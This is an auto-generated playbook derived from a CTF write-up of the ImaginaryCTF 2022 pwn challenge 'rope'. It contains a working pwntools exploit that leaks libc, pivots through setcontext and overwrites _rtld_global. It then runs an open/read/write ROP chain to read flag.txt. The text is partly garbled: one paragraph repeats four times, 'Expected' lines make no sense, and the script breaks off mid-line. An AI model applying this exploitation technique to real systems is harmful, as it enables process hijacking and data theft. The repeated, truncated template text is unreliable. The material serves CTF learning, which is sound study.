# rope

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-70BD2B351F688F5E`
> Repository: nobodyisnobody/write-ups
> Original path: imaginary.CTF.2022/pwn/rope/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/imaginary.CTF.2022/pwn/rope/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Imaginary.CTF.2022
**Difficulty:** 

## Description

was a pwn challenge from ImaginaryCTF 2022 edition. it is a classical "*execute after program exits*" type of pwn challenge. The reverse is very quick, here is the main function: So, the program gives you a free leak, as the address of libc puts() function. Then, you can write up to 256 bytes, in a buffer on .bss, at 0x404040 address. This data is not used, so it is probably something to help exploitation. Then you have a write primitive, you can write a 64 bits value where you want. Then the program exits by returning 0. The program has a seccomp that only allow us to use open, read,write syscalls, and so, that will forbid having a shell via execve.. That's a very classic pwn exercise, that

## Concept

was a pwn challenge from ImaginaryCTF 2022 edition. it is a classical "*execute after program exits*" type of pwn challenge. The reverse is very quick, here is the main function: So, the program gives you a free leak, as the address of libc puts() function. Then, you can write up to 256 bytes, in a buffer on .bss, at 0x404040 address. This data is not used, so it is probably something to help exploitation. Then you have a write primitive, you can write a 64 bits value where you want. Then the program exits by returning 0. The program has a seccomp that only allow us to use open, read,write syscalls, and so, that will forbid having a shell via execve.. That's a very classic pwn exercise, that

## Objective

Reproduce the documented solution for rope and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Rope
- Rope (command 2)

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Rope

was a pwn challenge from ImaginaryCTF 2022 edition. it is a classical "*execute after program exits*" type of pwn challenge. The reverse is very quick, here is the main function: So, the program gives you a free leak, as the address of libc puts() function. Then, you can write up to 256 bytes, in a buffer on .bss, at 0x404040 address. This data is not used, so it is probably something to help exploitation. Then you have a write primitive, you can write a 64 bits value where you want. Then the pr

```c
void
internal_function
_dl_fini (void)
{
  /* Lots of fun ahead.  We have to call the destructors for all still
     loaded objects, in all namespaces.  The problem is that the ELF
     specification now demands that dependencies between the modules
     are taken into account.  I.e., the destructor for a module is
     called before the ones for any of its dependencies.

     To make things more complicated, we cannot simply use the reverse
     order of the constructors.  Since the user might have loaded objects
     using `dlopen' there are possibly several other modules with its
     dependencies to be taken into account.  Therefore we have to start
     determining the order of the modules once again from the beginning.  */

  /* We run the destructors of the main namespaces last.  As for the
     other namespaces, we pick run the destructors in them in reverse
     order of the namespace ID.  */
#ifdef SHARED
  int do_audit = 0;
 again:
#endif
  for (Lmid_t ns = GL(dl_nns) - 1; ns >= 0; --ns)
    {
      /* Protect against concurrent loads and unloads.  */
      __rtld_lock_lock_recursive (GL(dl_load_lock));

      unsigned int nloaded = GL(dl_ns)[ns]._ns_nloaded;
      /* No need to do anything for empty namespaces or those used for
	 auditing DSOs.  */
      if (nloaded == 0
#ifdef SHARED
	  || GL(dl_ns)[ns]._ns_loaded->l_auditing != do_audit
#endif
	  )
	__rtld_lock_unlock_recursive (GL(dl_load_lock));
      else
	{
	  /* Now we can allocate an array to hold all the pointers and
```

**Expected:** returning 0.

### analysis: Rope (command 2)

was a pwn challenge from ImaginaryCTF 2022 edition. it is a classical "*execute after program exits*" type of pwn challenge. The reverse is very quick, here is the main function: So, the program gives you a free leak, as the address of libc puts() function. Then, you can write up to 256 bytes, in a buffer on .bss, at 0x404040 address. This data is not used, so it is probably something to help exploitation. Then you have a write primitive, you can write a 64 bits value where you want. Then the pr

```python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("./vuln_patched")
libc = ELF("./libc-2.23.so")
ld = ELF("./ld-2.23.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]

rop = ROP(exe)

host, port = "rope.chal.imaginaryctf.org", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

p.recvuntil('0x',drop=True)
libc.address = int(p.recvuntil('\n',drop=True),16) - libc.sym['puts']
print('libc base = '+hex(libc.address))
rop = ROP(libc)

pivot = libc.address + 0x000000000007a35d #  mov rax, qword ptr [rdi + 0xd8] ; call qword ptr [rax + 0x48]
pivot2 = libc.address + 0x0000000000136b63 # mov rdi, qword ptr [rax] ; mov rax, qword ptr [rdi + 0x38] ; call qword ptr [rax + 0x20]
syscall = rop.find_gadget(['syscall', 'ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rdx = rop.find_gadget(['pop rdx', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]
xchg_edx_eax = libc.address + 0x0000000000145b07 # xchg edx, eax ; sub eax, edx ; ret
xchg_eax_edi = libc.address + 0x00000000000fe229 # xchg eax, edi; lea ebp, [rax + rax]; lea rax, [rip + 0x2c8d64]; ret;
ret = rop.find_gadget(['ret'])[0]

payload = p64(0x404040)+p64(0)*3+p64(libc.sym['setcontext']+53)+p64(0)*2+p64(0x404040)+p64(0)+p64(pivot2)
payload += p64(0)*3
payload += p64(0)+p64(0x404000)+p64(0xdeadbeef)*2+p64(0x100)+p64(0)*2+p64(0x404010)+p64(syscall)

p.sendline(payload)

p.sendline(str(libc.address+0x5f0040+3848))
p.sendline(str(libc.sym['gets']))

# We will use the setcontext gadget which we will use to pivot on buffer pointed by rdi
'''
Dump of assembler code for function setcontext:
   0x00007f0360916b50 :	push   rdi
   0x00007f0360916b51 :	lea    rsi,[rdi+0x128]
   0x00007f0360916b58 :	xor    edx,edx
   0x00007f0360916b5a :	mov    edi,0x2
   0x00007f0360916b5f :	mov    r10d,0x8
   0x00007f0360916b65 :	mov    eax,0xe
   0x00007f0360916b6a :	syscall 
   0x00007f0360916b6c :	pop    rdi
   0x00007f0360916b6d :	cmp    rax,0xfffffffffffff001
   0x00007f0360916b73 :	jae    0x7f0360916bd0 
   0x00007f0360916b75 :	mov    rcx,QWORD PTR [rdi+0xe0]
   0x00007f0360916b7c :	fldenv [rcx]
   0x00007f0360916b7e :	ldmxcsr DWORD PTR [rdi+0x1c0]
   0x00007f0360916b85 :	mov    rsp,QWORD PTR [rdi+0xa0]
   0x00007f0360916b8c :	mov    rbx,QWORD PTR [rdi+0x80]
   0x00007f0360916b93 :	mov    rbp,QWORD PTR [rdi+0x78]
   0x00007f0360916b97 :	mov    r12,QWORD PTR [rdi+0x48]
   0x00007f0360916b9b :	mov    r13,QWORD PTR [rdi+0x50]
   0x00007f0360916b9f :	mov    r14,QWORD PTR [rdi+0x58]
   0x00007f0360916ba3 :	mov    r15,QWORD PTR [rdi+0x60]
   0x00007f0360916ba7 :	mov    rcx,QWORD PTR [rdi+0xa8]
   0x00007f0360916bae :	push   rcx
   0x00007f0360916baf :	mov    rsi,QWORD PTR [rdi+0x70]
   0x00007f0360916bb3 :	mov    rdx,QWORD PTR [rdi+0x88]
   0x00007f0360916bba :	mov    rcx,QWORD PTR [rdi+0x98]
   0x00007f0360916bc1 :	mov    r8,QWORD PTR [rdi+0x28]
   0x00007f0360916bc5 :	mov    r9,QWORD PTR [rdi+0x30]
   0x00007f0360916bc9 :	mov    rdi,QWORD PTR [rdi+0x68]
   0x00007f0360916bcd :	xor    eax,eax
   0x00007f0360916bcf :	ret    
   0x00007f0360916bd0 :	mov    rcx,QWORD PTR [rip+0x37c2a1]        # 0x7f0360c92e78
   0x00007f0360916bd7 :	neg    eax
   0x00007f0360916bd9 :	mov    DWORD PTR fs:[rcx],eax
   0x00007f0360916bdc :	or     rax,0xffffffffffffffff
   0x00007f0360916be0 :	ret    
End of assembler dump.
'''

#rtld_global = libc.address + 0x5f0040
ld.address = libc.address + 0x3ca000
rtld_global = ld.sym['_rtld_global']

# we somewhat reconstruct values in rtld_global that we will overwrite (a bit, not too much..)
payload = p32(0)+p32(1)
payload += p64(0)+p64(1)+p64(0)*4+p64(1)+p64(0)*2+p64(5)+p64(0)+p64(0x00002aa03b3fdd31)
payload += p64(0)+p64(0x6b)+p64(3)
payload += p64(libc.address+0x5f1d80)+p64(libc.address+0x3cac80)+p64(ld.address)
payload += p64(0x0000000000404040)+p64(rtld_global+2568)+p64(0)+p64(0x5b84d8+libc.address)
payload += p64(0x5f09d8+libc.address)+p64(0)+p64(0x5f1020+libc.address)
payload += p64(0)+p64(0x404040)
payload = payload.ljust(0x600,b'\x00')
payload += p64(0xcafebabe)+p64(pivot)		# here we overwrite rtld_global+3856, that will be called next
p.sendline(payload)

# second payload --> open , read, write ROP
payload2 = b'flag.txt'.ljust(16,b'\x00')
payload2 += p64(pop_rdi)+p64(0x404000)+p64(pop_rsi)+p64(0)+p64(pop_rax)+p64(2)+p64(syscall)			# fd = open("flag.txt", O_RDONLY)
payload2 += p64(xchg_eax_edi)+p64(pop_rsi)+p64(0x404400)+p64(pop_rdx)+p64(0x100)+p64(pop_rax)+p64(0)+p64(syscall)	# read(fd, 0x404400, 0x100)
payload2 += p64(xchg_edx_eax)+p64(pop_rdi
```

**Expected:** returning 0.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `imaginary.CTF.2022/pwn/rope/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/imaginary.CTF.2022/pwn/rope/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
